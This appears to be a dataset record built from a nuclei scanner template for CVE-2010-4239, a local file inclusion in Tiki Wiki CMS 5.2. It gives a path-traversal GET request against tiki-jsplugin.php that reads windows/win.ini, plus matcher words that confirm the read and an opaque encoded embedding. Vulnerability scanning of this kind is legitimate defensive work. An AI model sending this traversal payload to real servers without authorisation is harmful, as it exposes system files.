# Slot: 4bbdfdb11ff49ded
## Domain
security/nuclei/critical

## Invariant
Tiki Wiki CMS Groupware 5.2 - Local File Inclusion

## Context
tags: cve, cve2010, tikiwiki, lfi, tiki, vuln
cwe: CWE-20
provenance: nuclei-templates/http/cves/2010/CVE-2010-4239.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/tiki-jsplugin.php?plugin=x&language=../../../../../../../../../../windows/win.ini']

## Gate
- word part=body values=['bit app support', 'fonts', 'extensions'] cond=and

## Embedding
8Of87Rvm8wbw9QcBCQf+Af8I+/oG+A/69RD8+AHJAPP9/wD+APfzDgQH7/zy+Qf5/QQD6PcT8/4fAu8GBf7MDv4PA/f+/vYLBB0KBAP++vL3A/H0ABQDEw38BOQnCev7HwD5f/D69wMSAvjuCAP3B/3sAuAG/vkEEPMd8wMJAwcRDfsE/wQTBPjrDfn8+f33/xbqCgHxBBPgEPcDGQf9EQH48TL44P0i+Orr/AkDAwL1DPgM8xL3EAQHAPkACPL37/UJ9wDyCfkhE/wH4gXw8gH8+QEP++8LAAIU8/EJ5Jn2/v3q4PsN8PwaBunu/gYf8gcZDP/0+Q4BKAID3f0T/ukJEPYVFBP8AAHeEfIEAAP0ABADDAz49wESBgMB//kZAw33Kv4IDQL4BBT//AT8DAH/BvcP9gEK+fL4A/4MBKP/CgkCBAnz6gcFDf7t+hQL/BrxAQ45/OsO/QoKHP0KDhIHBggFBQbzAun2Ae0K8gbzAvfkAhkPDvH+Cw7uCBPp

## Metadata
- source: marked
- severity: critical
